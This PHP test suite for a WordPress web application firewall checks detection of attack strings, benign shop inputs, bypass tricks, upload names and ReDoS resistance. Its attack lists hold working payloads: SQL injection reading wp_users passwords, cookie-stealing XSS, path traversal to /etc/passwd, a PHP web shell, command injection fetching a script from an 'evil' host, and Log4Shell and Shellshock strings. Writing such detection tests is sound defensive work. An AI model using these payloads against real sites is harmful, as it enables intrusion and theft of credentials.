<?php
require __DIR__ . '/bootstrap.php';
use FGShield\Firewall;

$fw = Firewall::instance();
function inputs( $target, $value ) {
	$base = array( 'path' => array(), 'query' => array(), 'body' => array(), 'cookie' => array(), 'ua' => array() );
	$base[ $target ] = array( 'x' => Firewall::normalize( $value ) );
	return $base;
}

echo "Angriffe (müssen erkannt werden):\n";
$attacks = array(
	array( 'query', "1' UNION SELECT user_pass FROM wp_users--" ),
	array( 'query', '1/**/UNION/**/SELECT/**/1,2,3' ),
	array( 'query', "1%2527%2520OR%25201%253D1" ),
	array( 'query', "admin' or '1'='1" ),
	array( 'query', "1) AND SLEEP(5)" ),
	array( 'query', "1') or ('1'='1" ),
	array( 'query', "x' or ascii(substr(user(),1,1))>64--" ),
	array( 'body', "x' AND extractvalue(1,concat(0x7e,version()))" ),
	array( 'query', '1; DROP TABLE wp_users' ),
	array( 'query', '1 and (select 1 from information_schema.tables)' ),
	array( 'query', '<script>alert(1)</script>' ),
	array( 'body', '<img src=x onerror=alert(document.cookie)>' ),
	array( 'query', '"><svg/onload=confirm(1)>' ),
	array( 'query', 'javascript:alert(1)' ),
	array( 'query', '&#x3C;script&#x3E;' ),
	array( 'body', '<script>' ),
	array( 'query', '../../../../etc/passwd' ),
	array( 'query', '..%252f..%252f..%252fwp-config.php' ),
	array( 'query', 'php://filter/convert.base64-encode/resource=index.php' ),
	array( 'query', 'http://evil.example/shell.txt?' ),
	array( 'body', "<?php system(\$_GET['c']); ?>" ),
	array( 'query', '; wget http://evil/x.sh' ),
	array( 'query', '`id`' ),
	array( 'query', '| cat /etc/passwd' ),
	array( 'ua', '${jndi:ldap://evil/a}' ),
	array( 'ua', '() { :; }; /bin/bash -c id' ),
	array( 'ua', 'sqlmap/1.7.2#stable (https://sqlmap.org)' ),
	array( 'ua', 'WPScan v3.8.22 (https://wpscan.com/wordpress-security-scanner)' ),
	array( 'cookie', 'O:8:"stdClass":1:{s:1:"a";s:1:"b";}' ),
	array( 'path', '/.env' ),
	array( 'path', '/.git/config' ),
	array( 'path', '/wp-config.php.bak' ),
	array( 'path', '/backup.sql.gz' ),
	array( 'path', '/wp-content/uploads/2024/05/shell.php' ),
	array( 'path', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php' ),
	array( 'path', '/phpmyadmin/' ),
	// Issue #5: engere SQLI-008/XSS-003 müssen echte Payloads weiter erkennen.
	array( 'query', '1 AND (SELECT 1 FROM wp_users LIMIT 1)=1' ),
	array( 'query', '1 or (select count(*) from users)>0' ),
	array( 'body', "1 and (select password from users where id=1)='a'" ),
	array( 'query', '(SELECT/**/password/**/FROM/**/users/**/LIMIT/**/1)' ), // ohne LIMIT/WHERE = Satzbau wie normales Englisch (bewusst erlaubt)
	array( 'query', '-1 union select group_concat(user_login) from wp_users' ),
	array( 'body', "concat_ws(':',user_login,user_pass)" ),
	array( 'query', 'javascript:void(0)' ),
	array( 'query', 'javascript://%0aalert(1)' ),
	array( 'body', "javascript:eval (location.hash.slice(1))" ),
	// Umgehungen aus dem Security-Review der engeren Regeln.
	array( 'query', "1 AND (SELECT password FROM users WHERE (id)=1)='a'" ),
	array( 'query', "1 and (select password from users)='a'" ),
	array( 'query', "1 AND (SELECT password FROM users WHERE 'id'='1')" ),
	array( 'query', 'javascript:void 0' ),
	array( 'body', "javascript: new Image().src='//x?'+1" ),
	array( 'query', 'javascript:alert?.(1)' ),
);
foreach ( $attacks as $a ) {
	$hit = $fw->evaluate( inputs( $a[0], $a[1] ) );
	check( null !== $hit, sprintf( '%-6s %-55s → %s', $a[0], substr( $a[1], 0, 55 ), $hit ? $hit['id'] : '-' ) );
}

echo "\nNormale Eingaben (dürfen NICHT blockieren):\n";
$benign = array(
	array( 'query', 'Wash & Curl Shampoo' ),
	array( 'query', 'Royals Trikot Größe L' ),
	array( 'body', "Bitte das Trikot mit Nummer 12 bedrucken, Name: O'Brien. Danke!" ),
	array( 'body', "Can you select (from the list below) the right size and ship it?" ),
	array( 'body', "Price is 10 € and shipping is free; I'd like it by Friday." ),
	array( 'body', "It's great - I'd order again. The \"best\" and cheapest merch!" ),
	array( 'body', 'Mein System (Windows) zeigt einen Fehler, exec time ist hoch.' ),
	array( 'body', 'Lieferung an: Musterstr. 1, 14467 Potsdam; Tel +49 331 123456' ),
	array( 'body', 'Rock & Roll and (more) or less = fun' ),
	array( 'query', 'redirect_to=https://shop.example.de/wp-admin/&reauth=1' ),
	array( 'query', 'post_type=product&orderby=price&order=desc' ),
	array( 'query', 'add-to-cart=123&quantity=2' ),
	array( 'query', 's=union berlin trikot' ),
	array( 'body', 'Hallo, ich hätte gern 3x <b>Cap</b> in Schwarz.' ),
	array( 'body', 'Email: max.mustermann@example.de' ),
	array( 'body', 'Please confirm my order #12345 asap' ),
	array( 'body', 'Rabattcode: ROYALS-2026; Zahlung per PayPal' ),
	array( 'cookie', 'a:2:{i:0;s:3:"foo";i:1;s:3:"bar";}' ),
	array( 'path', '/shop/trikot-home-2026/' ),
	array( 'path', '/wp-content/uploads/2026/05/logo.png' ),
	array( 'path', '/.well-known/acme-challenge/abc123' ),
	array( 'path', '/wp-json/wc/store/v1/cart' ),
	array( 'ua', 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1' ),
	array( 'query', 'utm_source=newsletter&utm_medium=email&utm_campaign=gameday' ),
	array( 'body', 'Ich bin 100% zufrieden & bestelle wieder' ),
	// Issue #5: Fehlalarme aus Suche und Bestellnotizen.
	array( 'query', 'Hoodie (select size from the list)' ),
	array( 'body', 'Shirt (select size(s) from the list where available)' ),
	array( 'body', 'please select one from the options' ),
	array( 'body', '(select from menu)' ),
	array( 'query', 'concat(Hoodie)' ),
	array( 'query', 'javascript: kurs Trikot' ),
	array( 'body', 'Javascript: Das Buch für Einsteiger' ),
);
foreach ( $benign as $b ) {
	$hit = $fw->evaluate( inputs( $b[0], $b[1] ) );
	check( null === $hit, sprintf( '%-6s %-55s %s', $b[0], substr( $b[1], 0, 55 ), $hit ? '→ ' . $hit['id'] . ' [' . $hit['match'] . ']' : '' ) );
}

echo "\nPasswortfelder werden ignoriert:\n";
$_GET = array(); $_POST = array( 'pwd' => "x' or 1=1 --", 'log' => 'micha' ); $_COOKIE = array();
$_SERVER['REQUEST_URI'] = '/wp-login.php'; $_SERVER['HTTP_USER_AGENT'] = 'Mozilla/5.0';
check( null === $fw->evaluate( $fw->collect_inputs() ), 'pwd-Feld mit SQL-Zeichen erlaubt' );
$_POST = array( 'log' => "admin' or '1'='1" );
check( null !== $fw->evaluate( $fw->collect_inputs() ), 'log-Feld mit SQLi blockiert' );

echo "\nUmgehungsversuche (WAF-Bypass-Klassen):\n";
$pad = str_repeat( 'A', 200000 );
check( null !== $fw->evaluate( inputs( 'body', $pad . '<script>alert(1)</script>' ) ), 'Payload nach 200 KB Polsterung erkannt' );
check( null !== $fw->evaluate( inputs( 'body', $pad . "' UNION SELECT 1" . $pad ) ), 'Payload mitten in 400 KB erkannt' );
check( null !== $fw->evaluate( inputs( 'query', "1 UNION" . str_repeat( ' ', 50000 ) . "SELECT 1" ) ), 'Whitespace-Polsterung zwischen Schlüsselwörtern erkannt' );
check( null !== $fw->evaluate( inputs( 'query', "1 UNION\t\n\r SELECT 1" ) ), 'Gemischte Whitespaces erkannt' );
$_GET = array(); $_COOKIE = array(); $_FILES = array();
$_POST = array();
for ( $i = 0; $i < 6000; $i++ ) { $_POST[ 'f' . $i ] = 'x'; }
$_POST['zz'] = '<script>alert(1)</script>';
$_SERVER['QUERY_STRING'] = '';
check( null !== $fw->evaluate( $fw->collect_inputs() ), 'Payload hinter 6000 Füll-Parametern erkannt (Überlauf-Feld)' );
$deep = '<script>x</script>'; for ( $i = 0; $i < 80; $i++ ) { $deep = array( 'a' => $deep ); }
$_POST = array( 'n' => $deep );
check( null !== $fw->evaluate( $fw->collect_inputs() ), '80-fach verschachtelter Parameter geprüft' );
$_POST = array();
$_FILES = array( 'upload' => array( 'name' => 'rechnung.pdf.php' ), 'multi' => array( 'name' => array( 'ok.jpg', 'shell.phtml' ) ) );
check( 'FILE-001' === ( $fw->evaluate( $fw->collect_inputs() )['id'] ?? '' ), 'Upload „rechnung.pdf.php“ blockiert' );
$_FILES = array( 'upload' => array( 'name' => array( 'logo.png', 'trikot.webp' ) ) );
check( null === $fw->evaluate( $fw->collect_inputs() ), 'Normale Bild-Uploads erlaubt' );
$_FILES = array();

echo "\nEvent-Handler-Scanner (Hinweise aus dem Copilot-Review):\n";
$xss = array(
	'<img src=x data-pad="' . str_repeat( 'a', 600 ) . '" onerror=console.log(1)>' => 'Handler hinter 600-Zeichen-Attribut',
	'<img src=x data-pad="' . str_repeat( 'a', 100000 ) . '" onerror=alert(1)>'   => 'Handler hinter 100-KB-Attribut (über Blockgrenze)',
	'<img alt=">" onerror=alert(1) src=x>'                                          => '„>“ im Attributwert in Anführungszeichen',
	'<img title="<" onerror=alert(1) src=x>'                                        => '„<“ im Attributwert',
	'<svg/onload=alert(1)>'                                                         => 'Schrägstrich als Trenner',
	'<img src="x"onerror=alert(1)>'                                                 => 'kein Leerzeichen nach Wert',
	"<a href='#' OnClick = 'x()'>"                                                  => 'Großschreibung, Leerzeichen um =',
);
foreach ( $xss as $payload => $label ) {
	check( null !== FGShield\Firewall::event_handler_in_tag( FGShield\Firewall::normalize( $payload ) ), $label );
}
check( null === FGShield\Firewall::event_handler_in_tag( 'Hallo, ich hätte gern 3x <b>Cap</b> online=sofort' ), 'Handler-ähnlicher Text außerhalb eines Tags erlaubt' );
check( null === FGShield\Firewall::event_handler_in_tag( '<p data-online="ja">Text</p>' ), 'Attribut mit „on“ im Namen (data-online) erlaubt' );
$t0 = microtime( true ); FGShield\Firewall::event_handler_in_tag( str_repeat( '<a b="', 200000 ) ); FGShield\Firewall::event_handler_in_tag( str_repeat( '<a ', 300000 ) . 'x' );
check( microtime( true ) - $t0 < 1.0, sprintf( 'Scanner linear: 2 MB bösartige Tag-Fragmente in %.2f s', microtime( true ) - $t0 ) );

echo "\nPfad-Normalisierung (Ausnahmen nicht per ../ umgehbar):\n";
check( '/wp-login.php' === FGShield\Firewall::normalize_path( '/wc-api/../wp-login.php' ), '/wc-api/../wp-login.php → /wp-login.php' );
check( '/wp-admin/x' === FGShield\Firewall::normalize_path( '/wc-api/%2e%2e/wp-admin/x' ), 'kodiertes %2e%2e aufgelöst' );
check( '/wc-api/' === FGShield\Firewall::normalize_path( '//wc-api//' ), 'doppelte Slashes' );

echo "\nReDoS-Resistenz (jede Regel gegen 1 MB bösartige Eingaben < 2 s):\n";
$evil = array( "'" . str_repeat( ' ', 1000000 ), str_repeat( '<a', 500000 ), str_repeat( "' or ", 200000 ), str_repeat( 'union ', 170000 ), str_repeat( '(select ', 120000 ), str_repeat( '../', 330000 ) );
$t0 = microtime( true );
foreach ( $evil as $e ) { $fw->evaluate( inputs( 'body', $e ) ); }
$dt = microtime( true ) - $t0;
check( $dt < 2.0, sprintf( '6 Angriffsmuster à ~1 MB in %.2f s geprüft', $dt ) );
done();
